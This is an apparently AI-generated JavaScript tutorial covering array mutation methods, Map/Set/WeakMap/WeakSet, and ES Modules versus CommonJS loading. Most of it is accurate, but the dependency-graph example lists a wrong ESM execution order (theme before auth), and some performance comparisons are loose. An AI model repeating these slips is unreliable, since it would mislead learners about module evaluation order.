* Core frameworks (React, GraphQL, Styled Components) rely on this mechanism

---

Would you like me to continue next with
👉 **“Prototypes, `__proto__`, [[Prototype]], and `Object.create()` internals”** — the next foundational block for JavaScript’s inheritance and memory model?



# 🧩 **Array Methods in JavaScript — Mutating vs Non-Mutating (Full Deep-Dive)**

Arrays in JavaScript are **mutable objects** — but not all array methods modify the original array.
This distinction — **mutating vs non-mutating** — is critical for writing clean, predictable code (especially in React, functional JS, and interview problems).

We’ll go through:

* All array methods grouped by mutation behavior,
* Internal logic, return types, complexity, and traps.

---

## 🧠 1. The Core Rule

| Type                         | Meaning                                                |
| ---------------------------- | ------------------------------------------------------ |
| **Mutating (Destructive)**   | Changes the *original* array in place                  |
| **Non-Mutating (Immutable)** | Returns a *new* array or value, leaves original intact |

Example:

```js
const arr = [1, 2, 3]
arr.push(4)       // mutates: arr = [1,2,3,4]
arr.concat([5])   // non-mutates: returns [1,2,3,4,5]
```

---

# 🔹 2. MUTATING METHODS

These **directly modify** the existing array.

| Method         | Description                                  | Return Value     | Mutation |
| -------------- | -------------------------------------------- | ---------------- | -------- |
| `push()`       | Add elements at the end                      | New length       | ✅        |
| `pop()`        | Remove last element                          | Removed element  | ✅        |
| `shift()`      | Remove first element                         | Removed element  | ✅        |
| `unshift()`    | Add elements at start                        | New length       | ✅        |
| `splice()`     | Add/remove at any index                      | Removed elements | ✅        |
| `sort()`       | Sort elements (lexicographically by default) | Sorted array     | ✅        |
| `reverse()`    | Reverse array order                          | Reversed array   | ✅        |
| `fill()`       | Replace elements with a static value         | Modified array   | ✅        |
| `copyWithin()` | Copy elements within the array               | Modified array   | ✅        |

---

## ⚙️ 2.1 `push()` & `pop()`

```js
const arr = [1, 2]
arr.push(3, 4)  // [1,2,3,4]
arr.pop()       // removes 4
```

* `push()` → adds at end
* `pop()` → removes last

Complexity: O(1)

---

## ⚙️ 2.2 `shift()` & `unshift()`

```js
const arr = [1, 2]
arr.shift()     // removes 1
arr.unshift(0)  // [0,2]
```

* `shift()` → removes first
* `unshift()` → adds at beginning

Complexity: O(n) (reindexing happens)

---

## ⚙️ 2.3 `splice(start, deleteCount, ...items)`

The Swiss Army Knife of arrays.

```js
const arr = [1, 2, 3, 4]
arr.splice(1, 2, 99, 100) // [1, 99, 100, 4]
```

* Removes elements (`deleteCount`)
* Inserts new items (`...items`)
* Mutates the array

Complexity: O(n)

---

## ⚙️ 2.4 `sort([compareFn])`

```js
const arr = [10, 2, 5]
arr.sort() // ["10","2","5"] → [10,2,5] sorted as strings => [10,2,5]
arr.sort((a, b) => a - b) // [2,5,10]
```

⚠️ Mutates original array
⚠️ Default sort = string comparison

---

## ⚙️ 2.5 `reverse()`

```js
const arr = [1, 2, 3]
arr.reverse() // [3, 2, 1]
```

Mutates array in place.

---

## ⚙️ 2.6 `fill(value, start?, end?)`

```js
const arr = [1, 2, 3, 4]
arr.fill(0, 1, 3) // [1, 0, 0, 4]
```

Fills positions with given value.

---

## ⚙️ 2.7 `copyWithin(target, start, end?)`

Copies a portion within the same array.

```js
const arr = [1, 2, 3, 4, 5]
arr.copyWithin(0, 3) // [4, 5, 3, 4, 5]
```

Mutates in place.

---

# 🔸 3. NON-MUTATING METHODS

These **return new arrays or values** without changing the original.

| Method                                                      | Description                    | Return Type | Mutation |
| ----------------------------------------------------------- | ------------------------------ | ----------- | -------- |
| `concat()`                                                  | Merge arrays                   | New array   | ❌        |
| `slice()`                                                   | Copy subarray                  | New array   | ❌        |
| `map()`                                                     | Transform each element         | New array   | ❌        |
| `filter()`                                                  | Filter elements by condition   | New array   | ❌        |
| `reduce()`                                                  | Fold array → single value      | Any         | ❌        |
| `reduceRight()`                                             | Like `reduce`, from right      | Any         | ❌        |
| `flat()`                                                    | Flatten nested arrays          | New array   | ❌        |
| `flatMap()`                                                 | Map + flatten (depth 1)        | New array   | ❌        |
| `includes()`                                                | Check existence                | Boolean     | ❌        |
| `indexOf()` / `lastIndexOf()`                               | Find index                     | Number      | ❌        |
| `find()` / `findIndex()` / `findLast()` / `findLastIndex()` | Conditional search             | Value/Index | ❌        |
| `join()`                                                    | Combine into string            | String      | ❌        |
| `toString()`                                                | Array → comma-separated string | String      | ❌        |
| `entries()` / `keys()` / `values()`                         | Return iterator                | Iterator    | ❌        |
| `forEach()`                                                 | Executes callback              | `undefined` | ❌        |
| `every()` / `some()`                                        | Test condition                 | Boolean     | ❌        |

---

## ⚙️ 3.1 `concat()`

```js
const a = [1, 2]
const b = [3, 4]
const c = a.concat(b)
```

✅ `a` stays `[1,2]`, returns new `[1,2,3,4]`

---

## ⚙️ 3.2 `slice(start?, end?)`

Returns shallow copy.

```js
const arr = [1, 2, 3, 4]
const part = arr.slice(1, 3) // [2,3]
```

✅ Does not modify original.

---

## ⚙️ 3.3 `map()`

```js
const arr = [1, 2, 3]
const doubled = arr.map(x => x * 2) // [2, 4, 6]
```

✅ Returns new array
✅ Length preserved
❌ Doesn’t mutate

---

## ⚙️ 3.4 `filter()`

```js
const arr = [10, 20, 30]
const above20 = arr.filter(x => x > 20) // [30]
```

✅ New array
❌ Original intact

---

## ⚙️ 3.5 `reduce()`

```js
const sum = [1, 2, 3].reduce((a, b) => a + b, 0) // 6
```

✅ Doesn’t mutate
✅ Returns single value

---

## ⚙️ 3.6 `flat()` and `flatMap()`

```js
const arr = [1, [2, [3]]]
arr.flat(2) // [1,2,3]
arr.flatMap(x => [x, x*2]) // [1,2,2,4,3,6]
```

✅ Returns new array
❌ Doesn’t mutate original

---

## ⚙️ 3.7 `find()` & `findIndex()`

```js
[10, 20, 30].find(x => x > 15) // 20
[10, 20, 30].findIndex(x => x > 15) // 1
```

---

## ⚙️ 3.8 `every()` & `some()`

```js
[1,2,3].every(x => x > 0) // true
[1,2,3].some(x => x > 2)  // true
```

✅ No mutation

---

## ⚙️ 3.9 `forEach()`

```js
const arr = [1, 2, 3]
arr.forEach((x, i) => console.log(x * i))
```

❌ Doesn’t return anything
✅ Doesn’t mutate unless you modify elements inside manually.

---

## ⚙️ 3.10 `join()`

```js
[1, 2, 3].join("-") // "1-2-3"
```

✅ Returns string
❌ Doesn’t modify array.

---

# 🔁 4. Mutating vs Non-Mutating Quick Reference

| Category                                 | Methods                                                                                                                             |
| ---------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------- |
| ✅ **Mutating (changes array)**           | `push`, `pop`, `shift`, `unshift`, `splice`, `sort`, `reverse`, `fill`, `copyWithin`                                                |
| ❌ **Non-Mutating (returns new/derived)** | `concat`, `slice`, `map`, `filter`, `reduce`, `flat`, `flatMap`, `find`, `some`, `every`, `includes`, `join`, `indexOf`, `toString` |

---

# ⚔️ 5. Common Traps

### ⚠️ 5.1 `sort()` mutates even when you think it doesn’t

```js
const arr = [3, 1, 2]
const sorted = arr.sort()
console.log(arr) // [1,2,3] (original changed)
```

✅ Safe alternative:

```js
const sorted = [...arr].sort()
```

---

### ⚠️ 5.2 `reverse()` mutates too

```js
const arr = [1, 2, 3]
arr.reverse()
console.log(arr) // [3,2,1]
```

✅ Safe:

```js
const reversed = [...arr].reverse()
```

---

### ⚠️ 5.3 `splice()` vs `slice()`

| Method     | Behavior               | Mutates? |
| ---------- | ---------------------- | -------- |
| `splice()` | remove/insert elements | ✅ Yes    |
| `slice()`  | copy portion           | ❌ No     |

```js
const arr = [1,2,3,4]
arr.splice(1,2) // [1,4]
arr.slice(1,2)  // returns [2], doesn’t modify
```

---

### ⚠️ 5.4 `fill()` overwrites contents

```js
const arr = [1, 2, 3]
arr.fill(0) // [0,0,0]
```

---

### ⚠️ 5.5 `map()` returns new array, but mutating inside callback still affects items

```js
const users = [{age: 10}, {age: 20}]
users.map(u => u.age++) // modifies internal objects
```

✅ For true immutability → deep clone each item.

---

# 🧩 6. Performance Comparison

| Operation       | Typical Complexity | Notes        |
| --------------- | ------------------ | ------------ |
| `push/pop`      | O(1)               | End of array |
| `shift/unshift` | O(n)               | Reindexing   |
| `splice`        | O(n)               | Variable     |
| `map/filter`    | O(n)               | New array    |
| `sort/reverse`  | O(n log n) / O(n)  | Mutates      |
| `flat`          | O(n * depth)       | New array    |

---

# 🧠 7. Immutability in Practice

When immutability matters (e.g., React state updates):
✅ Use **non-mutating** methods like:

* `map()`, `filter()`, `concat()`, `slice()`, `reduce()`

❌ Avoid:

* `push()`, `pop()`, `splice()`, `sort()`, `reverse()`

Example (React-safe):

```js
setItems(prev => [...prev, newItem]) // safe
```

---

# ⚙️ 8. Real-World Example

```js
let arr = [1, 2, 3, 4]

// MUTATING
arr.splice(1, 2)     // removes middle
arr.reverse()        // reverses in place
arr.push(9)          // adds to end
arr.sort()           // sorts original

// NON-MUTATING
const sliced = arr.slice(0, 2)
const mapped = arr.map(x => x * 10)
const filtered = arr.filter(x => x > 10)
const sum = arr.reduce((a,b)=>a+b,0)
```

---

# ⚡ 9. Rapid Fire (Interview Style)

1. `splice()` vs `slice()`? → `splice()` mutates, `slice()` doesn’t.
2. Does `map()` mutate? → No.
3. Does `sort()` mutate? → Yes.
4. Does `filter()` mutate? → No.
5. Which array method returns length? → `push()`, `unshift()`.
6. Which methods return removed elements? → `pop()`, `shift()`, `splice()`.
7. `reverse()` safe for immutability? → No.
8. Is `fill()` mutating? → Yes.
9. Does `flat()` mutate? → No.
10. Does `copyWithin()` mutate? → Yes.

---

# 🧾 10. Complete Reference Table

| Category      | Method         | Mutates? | Returns   | Description         |
| ------------- | -------------- | -------- | --------- | ------------------- |
| Add/Remove    | `push()`       | ✅        | Number    | Add end             |
| Add/Remove    | `pop()`        | ✅        | Element   | Remove end          |
| Add/Remove    | `shift()`      | ✅        | Element   | Remove start        |
| Add/Remove    | `unshift()`    | ✅        | Number    | Add start           |
| Add/Remove    | `splice()`     | ✅        | Array     | Remove/insert       |
| Reorder       | `sort()`       | ✅        | Array     | Sort in place       |
| Reorder       | `reverse()`    | ✅        | Array     | Reverse in place    |
| Modify        | `fill()`       | ✅        | Array     | Replace values      |
| Modify        | `copyWithin()` | ✅        | Array     | Copy within         |
| Combine       | `concat()`     | ❌        | Array     | Merge arrays        |
| Extract       | `slice()`      | ❌        | Array     | Copy subarray       |
| Transform     | `map()`        | ❌        | Array     | Transform values    |
| Filter        | `filter()`     | ❌        | Array     | Filter by condition |
| Reduce        | `reduce()`     | ❌        | Any       | Fold to value       |
| Flatten       | `flat()`       | ❌        | Array     | Flatten nested      |
| Flatten + Map | `flatMap()`    | ❌        | Array     | Map + flatten       |
| Test          | `some()`       | ❌        | Boolean   | At least one true   |
| Test          | `every()`      | ❌        | Boolean   | All true            |
| Search        | `find()`       | ❌        | Element   | First match         |
| Search        | `findIndex()`  | ❌        | Index     | First match index   |
| Include       | `includes()`   | ❌        | Boolean   | Check presence      |
| Iterate       | `forEach()`    | ❌        | undefined | Iterate items       |
| Join          | `join()`       | ❌        | String    | Join elements       |
| Convert       | `toString()`   | ❌        | String    | Array to string     |

---

# ⚡ Final Summary

* **Mutating methods** → modify array directly
  `push`, `pop`, `shift`, `unshift`, `splice`, `sort`, `reverse`, `fill`, `copyWithin`
* **Non-mutating methods** → return new array/value
  `map`, `filter`, `slice`, `concat`, `reduce`, `flat`, `some`, `find`, etc.
* **Rule:** if the method’s name sounds like *edit* (push/splice/reverse/sort), it likely mutates.

---

# 🧭 **Maps, Sets, WeakMaps, WeakSets — Full Internal Breakdown**

These four are **specialized collection types** in JavaScript that go beyond plain objects and arrays.
They’re optimized for different use-cases — unique values, key-value pairs, and memory-safe weak references.

Let’s go layer by layer — **internals, performance, iteration, and edge cases** — with zero gaps.

---

## 🧠 1. Why These Structures Exist

Traditional objects (`{}`) and arrays (`[]`) have limitations:

| Problem with Objects         | Solution                                               |
| ---------------------------- | ------------------------------------------------------ |
| Only string/symbol keys      | ✅ Map allows any type (object, number, function, etc.) |
| Inherited keys via prototype | ✅ Map keys are pure — no inheritance                   |
| Unordered key iteration      | ✅ Map preserves insertion order                        |
| Weak referencing impossible  | ✅ WeakMap/WeakSet allow GC cleanup                     |

---

# 🗺️ **MAP**

---

## ⚙️ 2. Definition

`Map` is a key-value collection where **keys can be of any type** (including objects).

```js
const map = new Map()
map.set("a", 1)
map.set({ b: 2 }, "obj")
map.set(42, "num")
```

---

## 🧩 3. Core Methods

| Method             | Description                      |
| ------------------ | -------------------------------- |
| `.set(key, value)` | Adds or updates a key-value pair |
| `.get(key)`        | Retrieves a value                |
| `.has(key)`        | Checks key existence             |
| `.delete(key)`     | Removes key                      |
| `.clear()`         | Removes all                      |
| `.size`            | Returns number of entries        |

---

### Example:

```js
const user = new Map()
user.set("name", "Arjuna")
user.set("age", 27)

user.get("name") // "Arjuna"
user.has("age")  // true
user.delete("age")
```

---

## ⚙️ 4. Iteration Over Map

Maps preserve **insertion order**.

| Iterator            | Output               |
| ------------------- | -------------------- |
| `.keys()`           | keys                 |
| `.values()`         | values               |
| `.entries()`        | `[key, value]`       |
| `[Symbol.iterator]` | same as `.entries()` |

```js
for (const [key, value] of user) console.log(key, value)
```

Spread and destructuring work:

```js
[...user] // [['name', 'Arjuna']]
```

---

## 🧠 5. Comparison — Object vs Map

| Feature                    | Object                        | Map                        |
| -------------------------- | ----------------------------- | -------------------------- |
| Key Type                   | String/Symbol only            | Any type                   |
| Order                      | Unordered (before ES6)        | Insertion order            |
| Iterable                   | No (needs `Object.entries()`) | Yes (`for...of`)           |
| Size                       | Manual via `Object.keys()`    | `.size` property           |
| Performance for large data | Slower (string hashing)       | Faster (internal hash map) |
| Prototype pollution        | Possible                      | None                       |

---

## ⚡ 6. Use Case Example

```js
const users = new Map()
const objKey = { id: 1 }

users.set(objKey, { name: "Arjuna" })
console.log(users.get(objKey)) // { name: "Arjuna" }
```

If you used an object as key in a plain object, it would get stringified — `[object Object]`, causing collisions.
Map preserves object identity.

---

# 🧰 **SET**

---

## ⚙️ 7. Definition

`Set` is a collection of **unique values** (no duplicates), similar to a mathematical set.

```js
const set = new Set([1, 2, 2, 3])
console.log(set) // Set(3) {1, 2, 3}
```

---

## 🧩 8. Core Methods

| Method           | Description                     |
| ---------------- | ------------------------------- |
| `.add(value)`    | Adds value (duplicates ignored) |
| `.has(value)`    | Checks existence                |
| `.delete(value)` | Removes value                   |
| `.clear()`       | Removes all                     |
| `.size`          | Count of unique elements        |

---

### Example:

```js
const visited = new Set()
visited.add("home").add("profile").add("home")

visited.has("profile") // true
visited.size // 2
```

---

## ⚙️ 9. Iteration in Set

| Iterator            | Output                 |
| ------------------- | ---------------------- |
| `.values()`         | Values                 |
| `.keys()`           | Alias of `.values()`   |
| `.entries()`        | `[value, value]` pairs |
| `[Symbol.iterator]` | Same as `.values()`    |

```js
for (const val of visited) console.log(val)
```

---

## 🧠 10. Set vs Array

| Feature           | Array      | Set                |
| ----------------- | ---------- | ------------------ |
| Allows duplicates | ✅          | ❌                  |
| Index access      | ✅          | ❌                  |
| Order             | Indexed    | Insertion order    |
| Iteration         | Indexed    | Value-based        |
| Search time       | O(n)       | O(1) (hash lookup) |
| Conversion        | `[...set]` | `new Set(array)`   |

---

## ⚡ 11. Common Set Operations

```js
const a = new Set([1, 2, 3])
const b = new Set([3, 4, 5])

// Union
const union = new Set([...a, ...b]) // {1,2,3,4,5}

// Intersection
const inter = new Set([...a].filter(x => b.has(x))) // {3}

// Difference
const diff = new Set([...a].filter(x => !b.has(x))) // {1,2}
```

---

# 🧱 **WEAKMAP**

---

## ⚙️ 12. Definition

`WeakMap` is a special Map where **keys must be objects**,
and they are held **weakly** — meaning, if the object is garbage-collected, the entry disappears automatically.

```js
let obj = { name: "Arjuna" }
const weak = new WeakMap()

weak.set(obj, "meta")
obj = null // Object becomes unreachable
// Entry auto-removed from WeakMap
```

---

## 🧩 13. Properties

| Property  | WeakMap                                |
| --------- | -------------------------------------- |
| Keys      | Only objects                           |
| Values    | Any type                               |
| Auto GC   | ✅ Yes                                  |
| Iteration | ❌ No (no `.keys()`, `.values()`, etc.) |
| Countable | ❌ No `.size`                           |
| Use-case  | Private data / memory-safe caching     |

---

### Example:

```js
const cache = new WeakMap()
function getData(obj) {
  if (!cache.has(obj)) cache.set(obj, expensiveComputation(obj))
  return cache.get(obj)
}
```

---

## ⚡ 14. Why Weak?

Because the reference is **not strong** — if the key object is unreachable elsewhere, GC can reclaim it.

WeakMaps prevent **memory leaks** in caching patterns.

---

# 🧱 **WEAKSET**

---

## ⚙️ 15. Definition

`WeakSet` is a collection of **object references** held weakly.

* Only objects allowed.
* No primitive values.
* Non-enumerable and non-iterable.

```js
let user = { id: 1 }
const weakSet = new WeakSet()
weakSet.add(user)
user = null // entry auto-removed
```

---

## 🧩 16. Core Methods

| Method         | Description             |
| -------------- | ----------------------- |
| `.add(obj)`    | Adds object             |
| `.has(obj)`    | Checks if object exists |
| `.delete(obj)` | Removes object          |

---

## ⚡ 17. Comparison Table

| Feature           | Set           | WeakSet               |
| ----------------- | ------------- | --------------------- |
| Elements          | Any type      | Objects only          |
| GC auto cleanup   | ❌             | ✅                     |
| Iterable          | ✅             | ❌                     |
| `.size` available | ✅             | ❌                     |
| ForEach support   | ✅             | ❌                     |
| Use-case          | Unique values | Tracking live objects |

---

## 🧩 18. Use Case Example

Track active DOM elements without memory leaks:

```js
const activeElems = new WeakSet()

function track(elem) {
  activeElems.add(elem)
}

function untrack(elem) {
  activeElems.delete(elem)
}
```

When an element is removed from the DOM and unreachable,
GC cleans it from `WeakSet` automatically.

---

# ⚔️ 19. Comparison Summary — Map vs Set vs WeakMap vs WeakSet

| Feature            | Map                     | Set           | WeakMap              | WeakSet              |
| ------------------ | ----------------------- | ------------- | -------------------- | -------------------- |
| Key Type           | Any                     | N/A           | Objects only         | Objects only         |
| Value Type         | Any                     | N/A           | Any                  | N/A                  |
| Prevent duplicates | N/A                     | ✅             | N/A                  | ✅                    |
| GC cleanup         | ❌                       | ❌             | ✅                    | ✅                    |
| Iterable           | ✅                       | ✅             | ❌                    | ❌                    |
| Size property      | ✅                       | ✅             | ❌                    | ❌                    |
| Keys() / Values()  | ✅                       | ✅             | ❌                    | ❌                    |
| Use-case           | General key-value store | Unique values | Private data / cache | Live object tracking |

---

## 🧠 20. WeakMap Example — Private Data in Classes

```js
const _private = new WeakMap()

class User {
  constructor(name) {
    _private.set(this, { name })
  }
  getName() {
    return _private.get(this).name
  }
}

const u = new User("Arjuna")
u.getName() // "Arjuna"
```

Here `_private` holds data per instance, but auto-cleans when instance is GCed.

---

## 🧩 21. Internal Behavior Summary

### Map

* Backed by hash tables internally.
* Keeps strong references to keys and values.
* Preserves order of insertion.

### Set

* Hash table for unique value lookup.
* Strong reference to stored values.

### WeakMap / WeakSet

* Keys (or values) weakly referenced.
* Auto garbage-collect when object is no longer reachable.
* Non-enumerable by design (to keep GC safety).

---

## ⚙️ 22. Real-World Uses

| Scenario                                | Solution |
| --------------------------------------- | -------- |
| Caching heavy computation by object     | WeakMap  |
| Tracking objects without leaks          | WeakSet  |
| Ordered key-value pairs                 | Map      |
| Deduplicating array data                | Set      |
| Efficient membership check              | Set      |
| Implementing private class fields       | WeakMap  |
| Handling “visited” objects in traversal | WeakSet  |

---

## 🧠 23. Rapid Fire (Interview Mode)

1. Can Maps have object keys? → Yes.
2. Can Sets store duplicates? → No.
3. Are WeakMaps iterable? → No.
4. Why are WeakMaps not iterable? → GC safety — keys may vanish anytime.
5. Can WeakSets store primitives? → No.
6. Do Maps preserve insertion order? → Yes.
7. How to clear a Map? → `.clear()`
8. How to check WeakMap size? → Impossible.
9. Can a WeakMap key be garbage collected? → Yes, when no other reference exists.
10. Which is faster for membership lookup: Array or Set? → Set (O(1) vs O(n)).

---

## ⚔️ 24. Common Pitfalls

### Pitfall 1 — Object keys in normal objects:

```js
const obj = {}
const key = {}
obj[key] = 123
console.log(obj) // {"[object Object]":123}
```

→ Use `Map` instead.

---

### Pitfall 2 — WeakMap iteration

```js
const w = new WeakMap()
// w.forEach(...) ❌
// [...w] ❌
```

---

### Pitfall 3 — WeakMap key type

```js
const w = new WeakMap()
w.set(1, "num") // ❌ TypeError
```

---

### Pitfall 4 — Reference loss

```js
let user = { name: "A" }
const cache = new WeakMap()
cache.set(user, "data")
user = null // entry gone forever
```

---

## 🧾 25. Diagram — Memory Behavior

```
        ┌───────────────────────────┐
        │ WeakMap                  │
        │   key(obj1) ──┬────────┐ │
        │                │        │ │
        │              value1     │ │
        └────────────────────────┘ │
                         │
                 obj1 becomes unreachable
                         │
                     GC cleanup
```

---

## ⚙️ 26. Performance Overview

| Operation    | Object  | Map             | Set      |
| ------------ | ------- | --------------- | -------- |
| Lookup       | O(1)    | O(1)            | O(1)     |
| Insert       | O(1)    | O(1)            | O(1)     |
| Delete       | O(1)    | O(1)            | O(1)     |
| Iteration    | Slower  | Faster          | Faster   |
| Memory usage | Compact | Slightly higher | Moderate |

---

## 🧩 27. Conversion Patterns

### Object → Map

```js
const obj = { a: 1, b: 2 }
const map = new Map(Object.entries(obj))
```

### Map → Object

```js
const obj2 = Object.fromEntries(map)
```

### Array → Set

```js
const set = new Set([1, 2, 3, 1])
```

### Set → Array

```js
const arr = [...set]
```

---

## ⚡ Final Summary

| Collection  | Type        | Unique? | Key Type     | Iterable | GC Safe | Use-case           |
| ----------- | ----------- | ------- | ------------ | -------- | ------- | ------------------ |
| **Map**     | Key-Value   | N/A     | Any          | ✅        | ❌       | General data store |
| **Set**     | Values only | ✅       | Any          | ✅        | ❌       | Unique list        |
| **WeakMap** | Key-Value   | N/A     | Objects only | ❌        | ✅       | Private metadata   |
| **WeakSet** | Values only | ✅       | Objects only | ❌        | ✅       | Object tracking    |

---

## 🧠 TL;DR

* **Map** → Key-value store (any type keys).
* **Set** → Unique values.
* **WeakMap** → Object-keyed map with auto cleanup.
* **WeakSet** → Object-only set with auto cleanup.
* Weak collections = **non-iterable**, **GC-aware**, **no `.size`**.
* Strong collections = **iterable**, **countable**, **structured**.

---





---

## **1️⃣ Module Loading Timeline Diagram (ES Modules)**

ESM loading is **asynchronous, dependency-driven, and pre-scanned** before any code runs.
When you execute a module (`main.js`), the JS engine **builds the dependency graph first**, then executes in topological order.

---

### **Step-by-Step Process**

**Example:**

```js
// main.js
import { a } from './a.js';
console.log('main');

// a.js
import { b } from './b.js';
console.log('a');

// b.js
console.log('b');
```

---

### **Timeline**

```
          ┌─────────────────────────────────────────────┐
          │          MODULE LOADING TIMELINE            │
          └─────────────────────────────────────────────┘

Step 1: Parse main.js
    ↓
Step 2: Discover dependency → a.js
    ↓
Step 3: Parse a.js → discovers dependency → b.js
    ↓
Step 4: Parse b.js → no more imports
    ↓
Step 5: Build dependency graph (b → a → main)
    ↓
Step 6: Execute leaf first (b.js)
    ↓
Step 7: Execute a.js (after b resolved)
    ↓
Step 8: Execute main.js (after a resolved)

OUTPUT:
b
a
main
```

✅ **Key facts:**

* Imports are resolved **before execution starts.**
* Execution is **in dependency order** (leaf → root).
* Each module executes **once only** and is **cached** for future imports.

---

### **Contrast — CommonJS Timeline (require)**

```js
// main.js
const a = require('./a.js');
console.log('main');

// a.js
const b = require('./b.js');
console.log('a');

// b.js
console.log('b');
```

**Execution order:**

```
main requires a → executes a
a requires b → executes b
Then returns back
b
a
main
```

Looks similar, but **execution happens at runtime**, not at load-time scan.
Each `require()` is executed immediately — synchronous blocking.

---

### **ESM Timeline (Asynchronous, Static)**

```
Phase 1 (Parsing):  Discover all imports
Phase 2 (Linking):  Resolve dependencies
Phase 3 (Evaluation): Execute in dependency order
```

**Result:**
Deterministic, predictable load — ideal for tree-shaking and parallel fetching.

---

## **2️⃣ Dependency Graph Visualization**

A **dependency graph** represents all modules and their import relationships.
Think of each module as a node, and each `import` as a directed edge.

---

### **Example**

```js
// main.js
import { login } from './auth.js';
import { render } from './ui.js';

// auth.js
import { api } from './network.js';

// ui.js
import { theme } from './theme.js';

// network.js
// theme.js
```

---

### **Graph Representation**

```
        ┌───────────────┐
        │   main.js     │
        ├───────────────┤
        │  imports →    │
        │   auth.js     │
        │   ui.js       │
        └──────┬────────┘
               │
    ┌──────────┴────────────┐
    ▼                       ▼
 auth.js                 ui.js
    │                       │
    │ imports network.js     │ imports theme.js
    ▼                       ▼
 network.js             theme.js
```

**Execution order:**
`network.js → theme.js → auth.js → ui.js → main.js`

---

### **Why it matters**

* JS engines use this graph to determine execution order.
* Tools (like Webpack, Rollup, Vite) use it for:

  * **Tree-shaking** (remove unused exports)
  * **Code splitting** (load chunks lazily)
  * **Dependency optimization**

---

### **Circular Dependency Graph Example**

```
A → B → C → A
```

This forms a cycle — ESM allows it, but one of the modules may see partial (undefined) exports when not yet initialized.

---

## **3️⃣ CommonJS vs ES Modules — Comparison Chart**

| Feature                   | **CommonJS (CJS)**                           | **ES Modules (ESM)**                    |
| ------------------------- | -------------------------------------------- | --------------------------------------- |
| **Syntax**                | `require()` / `module.exports`               | `import` / `export`                     |
| **Loading time**          | **Runtime** (executed when `require()` runs) | **Parse-time** (before code executes)   |
| **Execution**             | **Synchronous**                              | **Asynchronous**                        |
| **File extension**        | `.js` (default)                              | `.mjs` or `.js` with `"type": "module"` |
| **Top-level await**       | ❌ Not supported                              | ✅ Supported                             |
| **Strict mode**           | Optional                                     | Always strict                           |
| **Scope**                 | Function-scoped                              | File-scoped                             |
| **Exports**               | Copy of value                                | **Live binding** (updates dynamically)  |
| **Caching**               | Once per process (by path)                   | Once per dependency graph               |
| **Import hoisting**       | ❌ No (runtime call)                          | ✅ Yes (pre-parsed)                      |
| **Circular dependencies** | Supported but static snapshot                | Supported with live partial bindings    |
| **Tree-shaking**          | ❌ Not possible                               | ✅ Yes (static imports allow it)         |
| **Interop**               | Native in Node.js                            | via `import()` or `createRequire()`     |
| **Dynamic loading**       | ✅ Using `require()` anywhere                 | ✅ Using `await import()`                |
| **Use case**              | Legacy Node modules                          | Modern JS (browser + Node)              |

---

### **Summary Visualization**

**CommonJS:**

```
Require → Load → Execute Immediately
```

**ESM:**

```
Import → Parse Graph → Link → Execute after resolution
```

---

## **4️⃣ Module Loading Comparison Diagram**

### **CommonJS Flow**

```
require('A')
    ↓
Load file synchronously
    ↓
Execute immediately
    ↓
Return exported object
```

### **ESM Flow**

```
Encounter import
    ↓
Parse all modules (build graph)
    ↓
Link exports/imports (live bindings)
    ↓
Execute modules in dependency order
    ↓
Cache module instance
```

---

## **5️⃣ Top-Level Await in Module Loading**

Diagrammatically:

```
main.js
 ↓
await import('./data.js')
 ↓
data.js → contains top-level await
 ↓
pauses module graph evaluation until resolved
 ↓
resumes main.js
```

This ensures dependency readiness across modules using async initialization.

---

## **6️⃣ Visual Summary — Timeline + Graph + System Flow**

```
             ┌────────────────────────────┐
             │        MODULE GRAPH        │
             │  (Discovered via imports)  │
             └────────────┬───────────────┘
                          │
                ┌─────────▼──────────┐
                │  LINKING PHASE     │
                │ Resolve, Bindings  │
                └─────────┬──────────┘
                          │
                ┌─────────▼──────────┐
                │ EXECUTION PHASE    │
                │ Run dependencies   │
                └─────────┬──────────┘
                          │
                ┌─────────▼──────────┐
                │   MAIN MODULE      │
                │ Executes Last      │
                └────────────────────┘
```

---

## **7️⃣ Key Insights**

* **Static imports = predictable, analyzable.**
* **Dynamic imports = flexible, runtime-controlled.**
* **ESM is async & ordered; CJS is sync & sequential.**
* **ESM promotes optimization (tree-shaking, code-splitting).**
* **Both share module caching, but differ in when they execute.**

---

## **8️⃣ Interview One-Liner Summary**

> “ES Modules are statically analyzed and asynchronously loaded using import/export.
> CommonJS is synchronous and uses require().
> In ESM, module dependencies form a graph resolved before execution — static imports are hoisted, dynamic import() is runtime.”

---




---

# ** Modules (import / export)**

---

## **1️⃣ What Are Modules?**

Modules in JavaScript are **file-scoped units of code** that:

* Execute in **strict mode** by default.
* Have their own **private scope** (no pollution of global scope).
* Explicitly expose variables, functions, or classes via `export`.
* Import code from other modules using `import`.

---

## **2️⃣ Types of Modules in JavaScript**

| Module System        | Syntax                         | Used In                | Loading                |
| -------------------- | ------------------------------ | ---------------------- | ---------------------- |
| **ESM (ES Modules)** | `import` / `export`            | Browser, Node (modern) | Static (at parse-time) |
| **CommonJS (CJS)**   | `require()` / `module.exports` | Node (legacy)          | Dynamic (runtime)      |

ES Modules are **standardized**, **statically analyzable**, and **tree-shakeable**.
CommonJS is **synchronous**, **runtime-loaded**, and **not tree-shakeable**.

---

## **3️⃣ Export Syntax (ESM)**

You can export anything: variables, functions, classes, or objects.

### **Named Exports**

```js
// math.js
export const PI = 3.14;
export function add(a, b) { return a + b; }
export class Circle {}
```

Usage:

```js
import { PI, add } from './math.js';
console.log(add(PI, 2));
```

Rename while importing:

```js
import { add as sum } from './math.js';
```

---

### **Default Exports**

Each module can have **only one default export**.

```js
// utils.js
export default function log(msg) {
  console.log(msg);
}
```

Usage:

```js
import log from './utils.js';
log('hello');
```

You can rename default import freely because it’s position-based.

---

### **Combining Exports**

You can mix named and default exports:

```js
export default function main() {}
export const VERSION = '1.0';
```

Import both:

```js
import main, { VERSION } from './module.js';
```

---

### **Re-exporting (Aggregation)**

You can re-export from another module:

```js
export * from './math.js';
export { add as sum } from './math.js';
```

This merges exports without redeclaring.

---

## **4️⃣ Import Syntax (ESM)**

### **Named Imports**

```js
import { add, subtract } from './math.js';
```

### **Default Import**

```js
import math from './math.js';
```

### **Import Everything as Namespace**

```js
import * as MathUtil from './math.js';
console.log(MathUtil.add(1, 2));
```

---

### **Side-effect Imports**

If a module just runs code without exporting:

```js
// polyfill.js
console.log('polyfill loaded');

// main.js
import './polyfill.js';
```

---

## **5️⃣ Static vs Dynamic Imports**

| Type               | Syntax                                 | When Used                   | Behavior                      |
| ------------------ | -------------------------------------- | --------------------------- | ----------------------------- |
| **Static import**  | `import { x } from './mod.js'`         | At top level                | Resolved **before** code runs |
